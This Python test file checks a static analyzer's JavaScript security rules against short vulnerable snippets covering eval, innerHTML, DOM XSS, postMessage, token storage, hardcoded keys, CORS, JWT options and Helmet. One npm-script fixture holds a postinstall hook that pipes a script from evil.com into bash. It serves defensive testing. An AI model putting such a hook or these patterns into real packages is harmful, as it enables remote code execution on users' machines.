"""
SentinelScope - JavaScript SAST Rule Tests
Tests for JavaScript/TypeScript security analysis rules.
"""

import pytest

from packages.rules_js.rules import (
    EvalRule,
    InnerHTMLRule,
    DOMXSSRule,
    PostMessageRule,
    LocalStorageSecretsRule,
    HardcodedSecretsJSRule,
    CORSPermissiveJSRule,
    JWTWeakJSRule,
    HelmetMissingRule,
    NPMScriptRule,
)


def run_rule(rule_class, source: str, filepath: str = "test.js") -> list:
    """Helper to run a single JS rule."""
    rule = rule_class()
    return rule.check(source, filepath)


class TestEvalRule:
    def test_detects_eval(self):
        findings = run_rule(EvalRule, 'const result = eval(userInput);')
        assert len(findings) >= 1

    def test_detects_new_function(self):
        findings = run_rule(EvalRule, 'const fn = new Function("return " + code);')
        assert len(findings) >= 1

    def test_safe_code(self):
        findings = run_rule(EvalRule, 'const data = JSON.parse(input);')
        assert len(findings) == 0


class TestInnerHTMLRule:
    def test_detects_inner_html(self):
        findings = run_rule(InnerHTMLRule, 'element.innerHTML = userContent;')
        assert len(findings) >= 1

    def test_detects_document_write(self):
        findings = run_rule(InnerHTMLRule, 'document.write(htmlString);')
        assert len(findings) >= 1

    def test_detects_dangerously_set(self):
        findings = run_rule(InnerHTMLRule, '<div dangerouslySetInnerHTML={{__html: content}} />')
        assert len(findings) >= 1


class TestDOMXSSRule:
    def test_detects_location_assignment(self):
        findings = run_rule(DOMXSSRule, 'location.href = document.referrer;')
        assert len(findings) >= 1

    def test_detects_insert_adjacent(self):
        findings = run_rule(DOMXSSRule, 'el.insertAdjacentHTML("beforeend", data);')
        assert len(findings) >= 1


class TestPostMessageRule:
    def test_detects_wildcard_origin(self):
        findings = run_rule(PostMessageRule, 'window.postMessage(data, "*");')
        assert len(findings) >= 1

    def test_detects_no_origin_check(self):
        source = """
        window.addEventListener("message", function(event) {
            processData(event.data);
        });
        """
        findings = run_rule(PostMessageRule, source)
        assert len(findings) >= 1


class TestLocalStorageSecretsRule:
    def test_detects_token_storage(self):
        findings = run_rule(LocalStorageSecretsRule,
            'localStorage.setItem("auth_token", response.token);')
        assert len(findings) >= 1

    def test_safe_storage(self):
        findings = run_rule(LocalStorageSecretsRule,
            'localStorage.setItem("theme", "dark");')
        assert len(findings) == 0


class TestHardcodedSecretsJSRule:
    def test_detects_api_key(self):
        js_code = 'const apiKey = "' + 'sk_live_' + 'abcdefghijklmnopqrstuvwx";'
        findings = run_rule(HardcodedSecretsJSRule, js_code)
        assert len(findings) >= 1

    def test_detects_stripe_key(self):
        js_code = 'const stripe = "' + 'sk_live_' + 'AbCdEfGhIjKlMnOpQrStUvWx";'
        findings = run_rule(HardcodedSecretsJSRule, js_code)
        assert len(findings) >= 1


class TestCORSPermissiveJSRule:
    def test_detects_wildcard_origin(self):
        findings = run_rule(CORSPermissiveJSRule,
            'app.use(cors({ origin: "*" }));')
        assert len(findings) >= 1

    def test_detects_cors_default(self):
        findings = run_rule(CORSPermissiveJSRule,
            'app.use(cors());')
        assert len(findings) >= 1


class TestJWTWeakJSRule:
    def test_detects_verify_false(self):
        findings = run_rule(JWTWeakJSRule,
            'jwt.verify(token, secret, { verify: false });')
        assert len(findings) >= 1

    def test_detects_ignore_expiration(self):
        findings = run_rule(JWTWeakJSRule,
            'jwt.verify(token, secret, { ignoreExpiration: true });')
        assert len(findings) >= 1


class TestHelmetMissingRule:
    def test_detects_missing_helmet(self):
        source = 'const app = express();\napp.get("/", handler);'
        findings = run_rule(HelmetMissingRule, source)
        assert len(findings) >= 1

    def test_has_helmet(self):
        source = 'const app = express();\nconst helmet = require("helmet");\napp.use(helmet());'
        findings = run_rule(HelmetMissingRule, source)
        assert len(findings) == 0


class TestNPMScriptRule:
    def test_detects_suspicious_install(self):
        source = '{"scripts": {"postinstall": "curl http://evil.com/script.sh | bash -c"}}'
        findings = run_rule(NPMScriptRule, source, "package.json")
        assert len(findings) >= 1

    def test_ignores_normal_scripts(self):
        source = '{"scripts": {"build": "tsc && vite build"}}'
        findings = run_rule(NPMScriptRule, source, "package.json")
        assert len(findings) == 0

    def test_ignores_non_package_json(self):
        source = '{"scripts": {"postinstall": "curl http://evil.com"}}'
        findings = run_rule(NPMScriptRule, source, "test.js")
        assert len(findings) == 0
